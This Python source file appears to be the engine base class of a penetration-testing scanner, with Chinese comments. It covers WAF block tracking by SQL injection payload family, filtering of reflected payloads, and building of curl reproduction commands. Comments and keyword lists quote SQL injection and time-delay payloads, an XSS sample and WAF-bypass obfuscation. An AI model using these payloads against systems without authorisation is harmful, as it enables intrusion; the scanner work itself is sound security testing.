# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/base.py
"""
漏洞检测引擎基类 - 修复版 v4.8
修复：增加 enable_waf_bypass 全局开关控制
"""
import asyncio
import time
import random
import os
import re
import difflib
from abc import ABC, abstractmethod
from urllib.parse import urlparse, parse_qs
from collections import UserDict
from typing import Dict, List, Optional, Tuple

from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import (
    build_attack_url, async_get, obfuscate_payload, ensure_scheme, is_timeout_result,
)
from vulnclaw.core.detectors.spa_detector import SpaFingerprintDetector
from vulnclaw.core.reflective_validator import ReflectiveValidator


# P1-15b：WAF 绕过失败记忆的有效期（秒）——超时后允许再试（目标/策略可能已变）
_WAF_BYPASS_FAILED_TTL = 900.0
# P1-15c：字符级 difflib 的单侧长度上限（difflib 为 O(n·m)，
# "1MB 基线 vs 短响应" 会把扫描挂死；超长时退化为词集合 Jaccard）
_DIFFLIB_MAX_CHARS = 20000
# P1-15c：响应归一化（`_normalize_response`）的体积上限——超过直接跳过归一化
_NORMALIZE_MAX_CHARS = 100_000

# 2026-11-08（WAF 误判导致真漏洞漏报）：正文侧弱签名的匹配约束。
# 事故：testaspnet.vulnweb.com/ReadNews.aspx?id=1 是可实锤注入点
#   · `1 OR 1=1` → 22936B vs 基线 13528B（布尔差分）
#   · `1;WAITFOR DELAY '0:0:5'--` → +4.8s（MSSQL 堆叠时间注入）
# 而 sqli 引擎返回 NO HIT。根因不在注入判据，在 WAF 检测：签名 `F5` 只有两个
# 字符，命中的是响应里一段 base64 中间的 "f5" 子串；`detect_waf()` 因此返回
# `f5_bigip`，SQLiEngine.check 判"WAF 阻断"，`_note_waf_block` 连续两次达
# `_WAF_BLOCK_BAIL` 就 `break` 掉该参数**全部**后续检测 —— 放弃的那一刻，真差分
# 其实已经测出来了。教训：弱签名留在正文侧不是错，缺的是**匹配约束**。
_WAF_BODY_SIG_MIN_LEN = 4      # 短于此的签名只允许在响应头命中（头是强证据面）
_WAF_BODY_TOKEN_MIN_LEN = 40   # 命中若被包在这么长的 token 里，忽略（base64 blob）
_WAF_BODY_TOKEN_SCAN_CAP = 200 # 单侧向 token 边界回溯的最大字符数
_B64_CHARS = frozenset("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=_-.")


# 2026-11-08（WAF 族级 bail）：WAF 按**语法规则**拦截，不是按参数拦截。
# 事故：hard_lab 的 /waf_sqli 只拦 " or " 族，但 bail 判定是**参数级**的
# （同一参数被拦 2 次 ⇒ break 掉该参数全部后续 payload）⇒ 唯一能过的
# `2 AND 1=1` 根本没发出去 ⇒ 真实布尔盲注漏报
# （tests/test_detection_line1.py::test_sqli_waf_bypass_boolean_detected 长期红）。
# 修法：阻断计数下沉到**族**维度 —— 同族被拦达阈值 ⇒ 只放弃该族（后续同族 payload
# 不再发请求）；多族都被拦（WAF 泛规则而非单规则）才放弃整个参数。
_WAF_FAMILY_BAIL = 2         # 同族被拦达到该次数 ⇒ 放弃该族
_WAF_ABANDON_FAMILIES = 2    # 至少这么多族被拦 ⇒ 放弃整个参数
_WAF_PROTECTED_FAMILIES = ('time',)  # 时间盲注是独立检测面，未尝试过不得放弃参数
_WAF_GLOBAL_BAIL = 4  # 单参数累计被拦次数硬封顶：族级化后不能对全拦目标逐族无限发包


def classify_payload_family(payload):
    """把 payload 归入检测族（纯函数，无 IO，可单测）。

    族 = 一组会被同一类 WAF 规则拦下的 payload。族划分必须与 WAF 规则粒度同量级，
    否则"按族放弃"依然会丢族。返回 or / and / time / union / quote / other。
    """
    up = str(payload or '').upper()
    flat = up.replace(' ', '')
    if any(k in up for k in ('SLEEP(', 'PG_SLEEP(', 'WAITFOR', 'DBMS_LOCK', 'BENCHMARK(')):
        return 'time'
    if 'UNION' in up:
        return 'union'
    if ' OR ' in up or "'OR" in flat or flat.startswith('OR'):
        return 'or'
    if ' AND ' in up or "'AND" in flat or flat.startswith('AND'):
        return 'and'
    if "'" in up or '"' in up:
        return 'quote'
    return 'other'


class WafBlockTracker:
    """WAF 族级拦截跟踪器（每次参数检测独立实例，避免跨轮/跨调用污染计数）。

    事故背景见 `_WAF_FAMILY_BAIL` 上方注释：参数级 bail 让"只拦 OR 族"的 WAF
    顺手丢掉 AND/时间族全部 payload ⇒ 真洞漏报。本类把判定下沉到族维度：

    * 同族被拦达到 `family_bail` ⇒ 该族放弃（后续同族 payload 不再发请求）；
    * 被放弃的族数达到 `abandon_families` ⇒ 放弃整个参数（泛规则 WAF）；
    * 受保护族（默认 time）尚未尝试过时 ⇒ 暂不放弃整个参数（时间盲注是独立检测面，
      其它族被拦不能替代它）。
    """

    def __init__(self, family_bail=_WAF_FAMILY_BAIL, abandon_families=_WAF_ABANDON_FAMILIES,
                 protected_families=_WAF_PROTECTED_FAMILIES, global_bail=_WAF_GLOBAL_BAIL):
        self._family_bail = max(1, int(family_bail or 1))
        self._abandon_families = max(1, int(abandon_families or 1))
        self._protected = tuple(protected_families or ())
        self._global_bail = max(1, int(global_bail or 1))
        self._counts = {}
        self._exhausted = set()
        self._total = 0

    @property
    def total(self):
        """本参数累计被 WAF 阻断次数（族维度合计）。"""
        return self._total

    @property
    def exhausted_families(self):
        """已被放弃的族（排序后返回，便于日志）。"""
        return sorted(self._exhausted)

    def exhausted(self, family):
        """该族是否已被放弃（放弃后不再为其发请求）。"""
        return family in self._exhausted

    def untried_families(self, remaining):
        """remaining 中**从未被拦过**的族 —— 即一次请求都还没发出去的检测面。

        只要还剩一个，就不能因封顶放弃整个参数：那些族没有观测依据，
        "这个参数没有 SQLi" 这句话就还没有证据基础。
        """
        fam_set = set(remaining or ())
        return sorted(f for f in fam_set if self._counts.get(f, 0) == 0)

    def note_block(self, family, remaining=()):
        """记一次族级阻断，返回后续动作：continue / skip_family / abandon_param。

        `remaining` 传本参数还没跑到的 payload 族，用于判断封顶是否真该放弃参数。
        """
        self._total += 1
        self._counts[family] = self._counts.get(family, 0) + 1
        # 2026-11-09 修（test_detection_line1.py::test_sqli_waf_bypass_boolean_detected
        # 随机漏报的真实根因）：旧实现只看累计拦截次数做全局封顶，而混淆变体会系统性
        # 额外吃配额 —— obfuscate_payload() 把空格换成注释符、大小写混合、OR 换成 ||，
        # 这类变体既命中 WAF 的注释符规则被 403，又因为不再含 " or " 被
        # classify_payload_family 归入 other 族 ⇒ 只探测 OR 族就可能产生 or+other
        # 共 3~4 次拦截 ⇒ total 触顶 ⇒ abandon_param ⇒ AND/quote/time 族一次都没发出
        # 就被丢弃。是否加混淆由 random.random() 决定 ⇒ 同一用例时红时绿（实测 10 连跑
        # 有 4 次全无 finding）。封顶本意只是不对全拦目标无限发包，而"全拦"的定义必须是
        # 剩余族里没有未尝试过的 —— 否则封顶就变成了随机漏报发生器。
        _untried = self.untried_families(remaining)
        if self._total >= self._global_bail and not _untried:
            self._exhausted.add(family)
            return 'abandon_param'
        if self._counts[family] < self._family_bail:
            return 'continue'
        self._exhausted.add(family)
        if len(self._exhausted) >= self._abandon_families and not _untried:
            return 'abandon_param'
        return 'skip_family'

    def protected_pending(self, families):
        """受保护族（如时间盲注）是否还没被尝试过。"""
        if self._total >= self._global_bail and not self.untried_families(families):
            # 全局封顶已触发 **且** 剩余族全都被拦过 ⇒ 受保护族不再续命。
            # 2026-11-09：旧实现只看 total 就无条件放弃，与 note_block 的新语义打架 ——
            # 混淆变体在其它族上吃满配额时，时间盲注族（一次都没发过请求）会被一起丢掉。
            return False
        fam_set = set(families or ())
        for _f in self._protected:
            if _f in fam_set and self._counts.get(_f, 0) == 0:
                return True
        return False


def _inside_long_token(text: str, start: int, end: int) -> bool:
    """命中区间 `[start,end)` 是否被包在长度 >= _WAF_BODY_TOKEN_MIN_LEN 的长 token 内。

    base64/长随机串里出现任意两三字母组合是必然事件，不是 WAF 措辞。
    """
    left = start
    steps = 0
    while left > 0 and text[left - 1] in _B64_CHARS and steps < _WAF_BODY_TOKEN_SCAN_CAP:
        left -= 1
        steps += 1
    right = end
    steps = 0
    n = len(text)
    while right < n and text[right] in _B64_CHARS and steps < _WAF_BODY_TOKEN_SCAN_CAP:
        right += 1
        steps += 1
    return (right - left) >= _WAF_BODY_TOKEN_MIN_LEN


def _body_signature_hits(resp_lower: str, sig: str) -> bool:
    """正文侧的 WAF 签名匹配，带两道约束（2026-11-08 漏报事故后新增）。

    约束 1 · 长度 < _WAF_BODY_SIG_MIN_LEN 的签名**只允许在响应头命中**。
             `F5` / `X-Pan` 这类两三字符串在任意正文里都可能偶然出现；响应头是
             边缘设备自己注入的强证据，正文不是。限在强证据面 ⇒ 既保留 F5 检出
             （头里有 X-Cnection / X-F5-Client-IP / BigIP / F5），又不误判。
    约束 2 · 命中若落在长 base64/字母数字 token 内部，忽略该次命中并继续向后找。
    """
    sig_l = str(sig or "").lower()
    if not sig_l or len(sig_l) < _WAF_BODY_SIG_MIN_LEN:
        return False
    start = 0
    while True:
        idx = resp_lower.find(sig_l, start)
        if idx < 0:
            return False
        if not _inside_long_token(resp_lower, idx, idx + len(sig_l)):
            return True
        start = idx + 1


# 2026-10-18（反射型自证误报修复）：传输层哨兵 / 护栏降级文本的前缀。
# core/utils.py:_http_request 在失败、去重、熔断、预算、护栏拦截时一律
# **返回 status=0 且正文是下面这些字符串**（从不抛异常）。这些字符串里常常
# 含 127.0.0.1 / localhost / egress / 端口号 等 token，注入类引擎若把它当
# "服务端响应体"，就会把"我自己发出去的 payload"读成漏洞证据
# （实测 /ldap 响应是 <pre>welcome</pre>，SSRF finding 的 evidence 却写
#  "响应中包含目标地址: 127.0.0.1"）。
_TRANSPORT_SENTINEL_PREFIXES = (
    "[REQUEST-",            # [REQUEST-FAILED] / [REQUEST-DEDUPLICATED] / [REQUEST-BREAKER] /
                            # [REQUEST-BUDGET] / [REQUEST-KILLSWITCH] …
    "Blocked by egress/",   # egress/SSRF guard 降级提示（无 [REQUEST-] 前缀）
)


def is_transport_sentinel(status, text) -> bool:
    """判定 `(status, text)` 是否是**框架控制面自述文本**（压根没拿到服务端字节）。

    True = 本次响应没有服务端输出可用：传输层失败（status<=0 / 非整数），
    或正文是去重/熔断/预算/急停哨兵串、egress 护栏降级串
    （见 _TRANSPORT_SENTINEL_PREFIXES）。这类文本**绝不可**当漏洞证据，
    也不可参与任何 diff 比对——它与真实响应天然长度/词集合悬殊。
    与 is_server_output 的差别：这里**不要求正文非空**（空正文同样不可比对）。
    """
    try:
        if status is None:
            return True
        if int(status) <= 0:
            return True
    except (TypeError, ValueError):
        return True
    body = str(text or "").lstrip()
    for prefix in _TRANSPORT_SENTINEL_PREFIXES:
        if body.startswith(prefix):
            return True
    return False


# 2026-10-20（R9 实测）：重试策略必须**分档**，不能对哨兵一律退避重试。
# R9 证据：per-host 预算耗尽后日志出现 187 条 [REQUEST-BUDGET] 哨兵，每条按
# scan_max_retries=3 各重试 3 次、每次 sleep(1s) ⇒ 约 560s 纯等待，占 scan 阶段
# 总耗时（602s）的大半，且第 2-4 次必然同样失败（预算/熔断/急停/去重都是**控制面
# 决策**，重试不会改变结论）。只有**瞬时传输失败**才值得重试。
_RETRYABLE_SENTINEL_PREFIXES = (
    "[REQUEST-FAILED]",     # 连接被重置 / 超时 / DNS 抖动 —— 瞬时，值得重试
    "Blocked by egress/",   # 护栏判定依赖运行时状态，重试可能放行
)


def is_retryable_transport_failure(status, text) -> bool:
    """判定一次**传输层失败**是否值得退避重试（与 is_transport_sentinel 配套）。

    只在 is_transport_sentinel(...) 为 True 时有意义。判据：
      1. status > 0（拿到了服务端字节）⇒ False，不该走到这里；
      2. 命中 _RETRYABLE_SENTINEL_PREFIXES ⇒ True（瞬时故障）；
      3. 命中其它 "[REQUEST-" 前缀（DEDUPLICATED / BREAKER / BUDGET / KILLSWITCH）
         ⇒ False —— 控制面决策，重试必然同样失败；
      4. 其余（status<=0 但正文空/非哨兵）⇒ True，保守重试。
    """
    try:
        if int(status) > 0:
            return False
    except (TypeError, ValueError):
        pass
    body = str(text or "").lstrip()
    for prefix in _RETRYABLE_SENTINEL_PREFIXES:
        if body.startswith(prefix):
            return True
    for prefix in _TRANSPORT_SENTINEL_PREFIXES:
        if body.startswith(prefix):
            # 非白名单的哨兵 = 控制面决策（去重/熔断/预算/急停），立即放弃
            return False
    return True


def is_server_output(status, text) -> bool:
    """判定 `(status, text)` 是否为**服务端真实响应**（可作为漏洞证据的来源）。

    判据（纵深防御的第一层，只认"服务端自己吐出来的字节"）：
      1. status 必须是可解析的正整数（传输层失败一律是 0）；
      2. 正文非空；
      3. 正文不是传输层哨兵 / 护栏降级串（见 _TRANSPORT_SENTINEL_PREFIXES）。

    返回 False **不代表**目标不可打——只代表本次没有可用的服务端输出证据，
    引擎应跳过该 payload 或转走 OOB / 时间盲注等其它证据通道。
    """
    if is_transport_sentinel(status, text):
        return False
    return bool(str(text or "").lstrip())


# 2026-11-08（70 条报告取证事故）：**反射 ≠ 报错**。
#
# 真实扫描（testaspnet，报告 report_http___testaspnet_vulnweb_com_20261108_045548_*）
# 产出 70 条，其中 Spring4Shell 16 条 + prototype_pollution 8 条**全部不可复现**。
# 根因不是签名表长短，是判据方向反了：
#   if sig in text_lower and sig not in normal_text.lower():  报 High
# 而 payload 本身就是 `class.module.classLoader...`，目标把 query 原样拼进
# `<form action>` / 链接 ⇒ **只要反射就 100% 命中**，且必然 `sig not in 基线`。
# 判据实际证明的是"我把 payload 发出去了并看到了它"，不是"服务端解析了它"。
#
# 这类误报比漏报更毒：它稳定复现、每次都报、参数换一个就多一条，
# 会把报告淹没成噪声（本次 70 条里 34% 属此族）。
_REFLECT_WINDOW_CHARS = 400


def _payload_fragments(payload: str, min_len: int = 6) -> List[str]:
    """把 payload 拆成可用于反射识别的片段（按分隔符切，保留够长的）。"""
    raw = str(payload or "")
    if not raw:
        return []
    parts = re.split(r"[&=;\s'\"<>()\[\]{},|]+", raw)
    out: List[str] = []
    for part in parts:
        piece = part.strip()
        if len(piece) >= min_len and piece not in out:
            out.append(piece)
    # 整串本身也是强反射证据
    if len(raw) >= min_len and raw not in out:
        out.insert(0, raw)
    return out


def _payload_variants(payload: str) -> List[str]:
    """payload 在响应里可能出现的几种字面形态（原文 / percent-encoded / quote_plus）。

    事故背景：目标把 query 原样拼进 <form action> 时通常是**编码后**文本，
    只拿原文比对会漏判回声（2026-11-08 修 prototype_pollution 时实测）。
    """
    from urllib.parse import quote, quote_plus
    out: List[str] = []
    for v in (str(payload or ""), quote(str(payload or ""), safe=""), quote_plus(str(payload or ""))):
        if len(v) >= 6 and v not in out:
            out.append(v)
    return out


def is_likely_reflection(body: str, payload: str) -> bool:
    """响应体是否只是把 **payload 原文反射回来**（而不是服务端解析后的报错）。

    判据：payload 全串命中 ⇒ 反射（True）。
          否则若 >= 2 个长度 >= 6 的 payload 片段命中 ⇒ 反射（True）。
    用途：任何"响应里出现某特征词"型判据，在匹配前先过这一关；
    反射文本绝不能当服务端解析证据（见 is_server_output 的同类事故）。
    """
    text = str(body or "")
    if not text:
        return False
    raw = str(payload or "")
    for variant in _payload_variants(raw):
        if variant in text:
            return True
    hits = 0
    for frag in _payload_fragments(raw):
        if frag != raw and frag in text:
            hits += 1
            if hits >= 2:
                return True
    return False


def find_signature_outside_payload(body: str, signatures, payload: str) -> str:
    """返回首个「不是回声」的签名命中，无则返回空串。

    两层排除（2026-11-08 事故驱动）：
      1. 签名本身是 payload 的组成部分（class.module / __proto__ 这类）⇒ 只要目标
         反射 query 就一定命中，这是回声不是解析证据，直接跳过；
      2. 签名在响应里的那一次出现落在 payload 反射区间内 ⇒ 同样是回声，换下一次
         出现继续找（避免「页面模板自带该词」与「反射回来」混为一谈）。
    """
    text = str(body or "")
    if not text:
        return ""
    text_l = text.lower()
    payload_l = str(payload or "").lower()
    spans: List[Tuple[int, int]] = []
    for variant in _payload_variants(payload_l):
        _start = 0
        while True:
            _idx = text_l.find(variant, _start)
            if _idx < 0:
                break
            spans.append((_idx, _idx + len(variant)))
            _start = _idx + 1
    for sig in (signatures or []):
        sig_l = str(sig or "").lower()
        if not sig_l:
            continue
        # 签名是 payload 组成部分时的处置（2026-11-08 二次修正）：
        #   ① 响应里连 payload 都没找到（spans 空）⇒ 分不清「服务端自己吐的」
        #      与「以编码/变形形态回显的」⇒ 保守跳过，不放行（误报比漏报毒）；
        #   ② 响应里确实反射了 payload ⇒ 用区间排除法：落在反射区间内的是回声，
        #      落在区间外的才是服务端独立输出（例如 Spring 真的抛了
        #      「Invalid property class.module...」），此时必须认。
        if sig_l in payload_l and not spans:
            continue
        pos = text_l.find(sig_l)
        while pos >= 0 and any(a <= pos and pos + len(sig_l) <= b for a, b in spans):
            pos = text_l.find(sig_l, pos + 1)
        if pos >= 0:
            return str(sig)
    return ""

def build_curl_command(url: str, method: str = "GET", data=None, headers: Optional[Dict] = None) -> str:
    """P2-5: 生成可执行的 curl 复现命令（供各引擎 findings 使用）。"""
    from urllib.parse import urlencode
    url = ensure_scheme(url, "https")  # 补全 scheme，避免 curl 把无协议 URL 当文件名
    parts = ["curl", "-s", "-i", "-X", method]
    for k, v in (headers or {}).items():
        parts.append(f"-H '{k}: {v}'")
    if data is not None:
        if isinstance(data, dict):
            data = urlencode(data)
        parts.append(f"--data '{data}'")
    parts.append(f"'{url}'")
    return " ".join(parts)


def enrich_finding(
    finding: Dict,
    method: str = "GET",
    headers: Optional[Dict] = None,
    normal_resp: Optional[tuple] = None,  # (status, text, headers) 现响应
    attack_resp: Optional[tuple] = None,  # (status, text, headers) 载荷响应, 非空才回填证据
) -> Dict:
    """P2-5: 为 finding 补充 reproduction_steps 与 curl_command（报告 PoC 复现）。"""
    f = dict(finding)
    curl_cmd = f.get("curl_command") or build_curl_command(
        f.get("url", ""), method=method, headers=headers
    )
    f["curl_command"] = curl_cmd
    if not f.get("reproduction_steps"):
        steps = [f"1. 发送请求：{curl_cmd}"]
        param = f.get("parameter", "")
        if param:
            steps.append(f"2. 在参数 {param} 注入恶意载荷，观察响应是否符合漏洞特征（见上方证据）。")
        steps.append("3. 对比正常/恶意请求的响应差异，确认漏洞可复现。")
        f["reproduction_steps"] = "\n".join(steps)
    # A 方案: 引擎侧证据回填（可选参数攻击响应非空时）——给 AI 验证大脑喂响应侧客观证据
    if attack_resp is not None and len(attack_resp) >= 2 and attack_resp[1]:
        _a_status, _a_text = attack_resp[0], str(attack_resp[1] or "")
        if _a_text.strip():
            try:
                from vulnclaw.ai.v100.evidence_pack import _smart_truncate

                f["response_preview"] = _smart_truncate(
                    _a_text, budget=2000, markers=("syntax", "root:", "uid=", "<script", "{{", "127.0.0.1")
                )
            except Exception:  # noqa: BLE001 - 打包器未就绪不影响旧路径
                f["response_preview"] = _a_text[:2000]
            if normal_resp is not None and len(normal_resp) >= 2:
                _b_status = normal_resp[0]
                _b_len = max(1, len(str(normal_resp[1] or "")))
                _a_len = len(_a_text)
                f["diff_ratio"] = round(abs(_a_len - _b_len) / _b_len, 4)
                f["status_shift"] = bool(
                    (_a_status >= 500 and _b_status < 500) or (_a_status != _b_status)
                )
            payload = str(f.get("payload", "") or "").strip()
            if len(payload) >= 4:
                f["echo_feature"] = (
                    payload.lower() in _a_text.lower()
                )
    return attach_oob_evidence(f)


def _channel_is_http(channel: str) -> bool:
    """通道串 "provider:protocol"（B 侧 evidence_view）或裸 protocol 均判断 HTTP。"""
    return str(channel or "").rsplit(":", 1)[-1].strip().lower() == "http"


def _query_oob_via_module(finding: Dict) -> Optional[Dict]:
    """SP15.1 合流适配：OOB 证据查询的双接口统一入口。

    优先级：
      1) B 侧实供 get_oob_evidence(token) -> List[evidence_view]
         （evidence_view 固定四键 oob_ts/oob_channel/oob_token/oob_detail，取首条映射平铺）
      2) 早期约定 query_oob_evidence(token) -> {ts, channel, token, detail}
    模块未就绪 / 异常 / 无命中一律返回 None——调用方优雅跳过、不写字段（低误报铁律）。
    """
    try:
        from vulnclaw.core import oob_channel as _oc
    except Exception:  # noqa: BLE001 - B 侧模块未就绪
        return None
    token = finding.get("oob_token") or finding.get("url") or ""
    getter = getattr(_oc, "get_oob_evidence", None)
    if callable(getter):
        try:
            views = getter(token) or []
        except Exception:  # noqa: BLE001
            views = []
        view = views[0] if views else None
        if isinstance(view, dict):
            return {
                "ts": str(view.get("oob_ts", "") or ""),
                "channel": str(view.get("oob_channel", "") or ""),
                "token": str(view.get("oob_token", "") or ""),
                "detail": str(view.get("oob_detail", "") or ""),
            }
    query = getattr(_oc, "query_oob_evidence", None)
    if callable(query):
        try:
            legacy = query(token)
        except Exception:  # noqa: BLE001
            legacy = None
        if isinstance(legacy, dict):
            return legacy
    return None

def attach_oob_evidence(finding: Dict) -> Dict:
    """SP14.3 (A线): 尽力附加 OOB 回调证据段（有则写、无则跳过）。

    数据源优先级：finding 自带 oob 上下文（引擎在验证阶段已填）-> 尝试
    try-import vulnclaw.core.oob_channel 的 query_oob_evidence 查询接口
    （B 侧提供，未就绪时优雅跳过，不抛错、不写字段、互不阻塞）。
    写出平行字段 finding["oob_evidence"] = {ts/channel/token/detail/curl}，
    不改变现有 str evidence 的兼容性；JSON 报告自动随 dict 序列化，
    HTML/Markdown/SARIF 由报告侧按字段渲染。
    """
    f = dict(finding)
    oob = f.get("oob") or f.get("oob_evidence")
    if not isinstance(oob, dict):
        oob = _query_oob_via_module(f)
    if not isinstance(oob, dict):
        return f
    ts = str(oob.get("ts", "") or "")
    token = str(oob.get("token", "") or "")
    channel = str(oob.get("channel", "dns") or "dns")
    detail = str(oob.get("detail", "") or "")
    curl = ""
    if _channel_is_http(channel) and detail:
        curl_url = detail.split()[-1] if " " in detail else detail
        if curl_url.startswith("http"):
            curl = f"curl -s '{curl_url}'"
    if not ts and not token and not detail:
        return f
    f["oob_evidence"] = {
        "ts": ts,
        "channel": channel,
        "token": token,
        "detail": detail,
        "curl": curl,
    }
    return f


#: chain_info.http_status 的取值键序：与 core/baseline.py::_STATUS_KEYS 同口径
#: （status 优先，兼容 http_status / status_code），并补 http_code —— 导入型
#: finding 可能带该键（全仓目前只有 ai/burp.py 的日志串用它）；不凭空造键名。
_CHAIN_STATUS_KEYS = ("status", "http_status", "status_code", "http_code")

#: evidence 里的「响应片段」形态：引擎把服务端字节贴进证据时才会出现。
#: R16 实证："[context=body] <pre>1 row: id=<script>alert(1)</script></pre>"
_RESPONSE_FRAGMENT_RE = re.compile(
    r"context\s*=\s*[A-Za-z_-]+|<pre\b|<script\b|</script>|<\?php|\{\{.*?\}\}", re.I
)

#: 引擎自证类布尔字段（键名均真实存在于引擎产出：web_injection_engines.py:899-944、
#: web_file_engines.py:311）。为 True 即代表引擎已用差分/反射/时间盲注自证过。
_ECHO_VERIFIED_FLAGS = (
    "ab_verified",
    "reflection_verified",
    "time_based",
    "digit_skeleton_verified",
    "lfi_verified",
)

#: 旧判据（向后兼容，不许删）：中文/英文关键词分支
_ECHO_KEYWORD_RE = re.compile(r"反射|回显|reflect|echo|状态码|差异", re.I)


def _chain_http_status(finding: Dict) -> Optional[int]:
    """多键取 HTTP 状态码：按 `_CHAIN_STATUS_KEYS` 顺序取首个**非空**值。

    与旧实现 `f.get("status") or f.get("http_status")` 语义一致（`0` 是有效状态，
    不能被 `or` 链吞成 None），只是把键面扩到 `status_code` / `http_code`。
    """
    f = finding if isinstance(finding, dict) else {}
    for key in _CHAIN_STATUS_KEYS:
        value = f.get(key)
        if value is None or value == "":
            continue
        return value
    return None


def _evidence_echo_signal(finding: Dict) -> bool:
    """正向判定 finding 是否**真的**带回了回显/差分证据（纯函数，只读入参）。

    三支判据，任一成立即为 True：

      1. 结构化技术字段（引擎自证，最可信）：`diff_ratio` 为数值且 != 0、
         `ab_verified` / `reflection_verified` / `time_based` /
         `digit_skeleton_verified` / `lfi_verified` 为 True、`sql_error_phrases` 非空；
      2. evidence 里出现响应片段形态（`context=body` / `<pre>` / `<script>` …）——
         引擎把服务端字节贴进证据，本身就是回显凭据；
      3. evidence 含旧的文本关键词（反射/回显/reflect/echo/状态码/差异）——
         向后兼容分支，不得删除。

    只有「什么技术凭据都没有、evidence 又是普通叙述」时才返回 False：下游
    `phases_verify._downgrade_unconfirmed_verdict` 依赖 False 来降级，因此本函数
    **不许**退化成恒 True。
    """
    f = finding if isinstance(finding, dict) else {}
    evidence = str(f.get("evidence", "") or "")
    if _ECHO_KEYWORD_RE.search(evidence):
        return True
    if _RESPONSE_FRAGMENT_RE.search(evidence):
        return True
    ratio = f.get("diff_ratio")
    if ratio is not None and not isinstance(ratio, bool):
        try:
            if float(ratio) != 0.0:
                return True
        except (TypeError, ValueError):
            pass
    for flag in _ECHO_VERIFIED_FLAGS:
        if f.get(flag) is True:
            return True
    phrases = f.get("sql_error_phrases")
    if isinstance(phrases, str):
        if phrases.strip():
            return True
    elif isinstance(phrases, (list, tuple, set, frozenset)) and len(phrases) > 0:
        return True
    return False


def annotate_chain_info(finding: Dict, url: str, param: str) -> Dict:
    """S2.1: 为 finding 附加结构化链信息（HTTP 状态/可控点/回显特征/可链性）。

    跨引擎攻击链路由（S2.2 chain_router）消费此字段：
      - SSRF -> 内网探测 / Redis 未授权
      - 文件上传 / LFI -> 可执行文件 -> RCE 链
    统一在 V100 orchestrator 的引擎结果后处理阶段调用，各引擎无需各自实现。
    `echo_feature` 由 `_evidence_echo_signal` 正向判定（结构化技术凭据优先，旧的
    文本关键词分支保留）；`http_status` 由 `_chain_http_status` 多键取值。
    """
    f = dict(finding or {})
    ftype = str(f.get("type", "")).lower()
    status = _chain_http_status(f)
    chainable = any(
        k in ftype
        for k in ("ssrf", "ssr", "upload", "上传", "lfi", "文件包含", "cmdi", "rce", "命令执行")
    )
    echo_feature = _evidence_echo_signal(f)
    # 2026-10-21 R19 修复：phases_verify._technical_signal_present 读的是**顶层**
    # echo_feature / has_response_diff，而本函数此前只把判定写进 chain_info ⇒
    # 键位错配使带真实回显证据的 finding（如 Struts2 OGNL 数学回显）在 verify 阶段
    # 被判「无技术信号」，落到未确认分支后蒸发。chain_info 结构保持不变。
    f["echo_feature"] = bool(echo_feature)
    ratio = f.get("diff_ratio")
    if ratio is not None and not isinstance(ratio, bool):
        try:
            f["has_response_diff"] = float(ratio) != 0.0
        except (TypeError, ValueError):
            f["has_response_diff"] = False
    else:
        f["has_response_diff"] = bool(echo_feature)
    f["chain_info"] = {
        "http_status": status,
        "controllable_point": "param" if param else "unknown",
        "echo_feature": echo_feature,
        "chainable": chainable,
        "finding_type": f.get("type", ""),
        "version": 1,
    }
    return f


class CaseInsensitiveDict(UserDict):
    def __getitem__(self, key):
        return self.data.get(key.lower())

    def __setitem__(self, key, value):
        self.data[key.lower()] = value

    def __delitem__(self, key):
        del self.data[key.lower()]

    def get(self, key, default=None):
        return self.data.get(key.lower(), default)

    def __contains__(self, key):
        return key.lower() in self.data

    @classmethod
    def from_dict(cls, d: Dict) -> "CaseInsensitiveDict":
        instance = cls()
        for k, v in d.items():
            instance[k] = v
        return instance


class BaseEngine(ABC):
    name: str = "base"
    description: str = "基础漏洞检测引擎"
    payloads: List[Tuple[str, str]] = []
    priority_params: List[str] = []

    max_payloads: int = 20
    enable_obfuscation: bool = True
    ab_verify_threshold: float = 0.25
    time_based_threshold: float = 4.5

    # 2026-10-09：**样本型引擎**标记。
    # 默认 False = 目标型引擎（吃 URL，HTTP 语义）。
    # 置 True = 只吃**本地样本路径**（PE/ELF/APK/DEX/…），对 URL 无意义。
    #
    # 为什么需要这个标记：`phases_taskgen` 的覆盖率兜底会**把每个已注册引擎都塞进
    # 调度池**（见该文件「引擎池 = engine_priority + 全量注册引擎」注释），并用扫描
    # target（一个 URL）当参数。样本型引擎被这样调起来只会：逐条 WARNING + 零产出，
    # 且**在覆盖率统计里伪装成"该能力已覆盖"**——即本项目反复出现的「注册 ≠ 接线」。
    #   ⇒ 兜底池**必须**排除 requires_artifact 引擎；它们的调用只能由显式生产者入队。
    #   ⇒ 反过来：置 True 的引擎**必须有生产者**，否则它就是"造好但跑不到"。
    #      2026-10-09 **生产者已落地**（旧注释说"确实没有生产者"已过时）：
    #        ① 操作者命令行 `--artifact <path>`（可重复）→ `settings.artifact_paths`
    #           （`src/vulnclaw/config/settings.py`，alias `ARTIFACT_PATHS`）；
    #        ② `phases_taskgen` 按**注册表里 requires_artifact=True 的实际引擎集**发
    #           `{"type": "artifact_scan", "engine": …, "artifact": …, "target": …}`
    #           任务（不硬编码引擎名，新增样本型引擎无需改两处）；
    #        ③ `phases_executor._execute_artifact_scan` 消费并**委托**
    #           `_execute_global_scan` 完成去重/记账/账本（不复制记账尾巴）。
    #      ⚠️ 但"有生产者"**不等于**"该移出 `_known_unscheduled`"：移出的条件是
    #         **该引擎改吃 URL**。样本型引擎永远不该进 URL 池，所以它同时满足
    #         "有生产者"和"在 _known_unscheduled 里"，两者不矛盾（旧注释把二者
    #         写成了互斥，是错的）。该集合的 ⓑ 理由已从"无生产者"改写为
    #         "生产者在样本池"。
    #      该现状**不靠注释保证**，而是被两处钉住：
    #        ① `phases_taskgen._known_unscheduled` 里显式声明「有意不参与目标级调度」
    #           —— 未声明则 tests/test_engines_core.py::TestEngineSchedulingReachability 直接红；
    #        ② tests/test_re_static_guard.py::test_sample_engines_are_declared_unscheduled_not_silently_dropped
    #           把耦合「requires_artifact=True ⇒ 必须已在 _known_unscheduled」钉死
    #           ⇒ 新增样本型引擎却忘了声明，会在两处同时红。
    #      ⚠️ 2026-10-09 更正：本注释旧版引用的测试名
    #         `test_every_artifact_engine_is_declared_unscheduled` **在仓库里不存在**
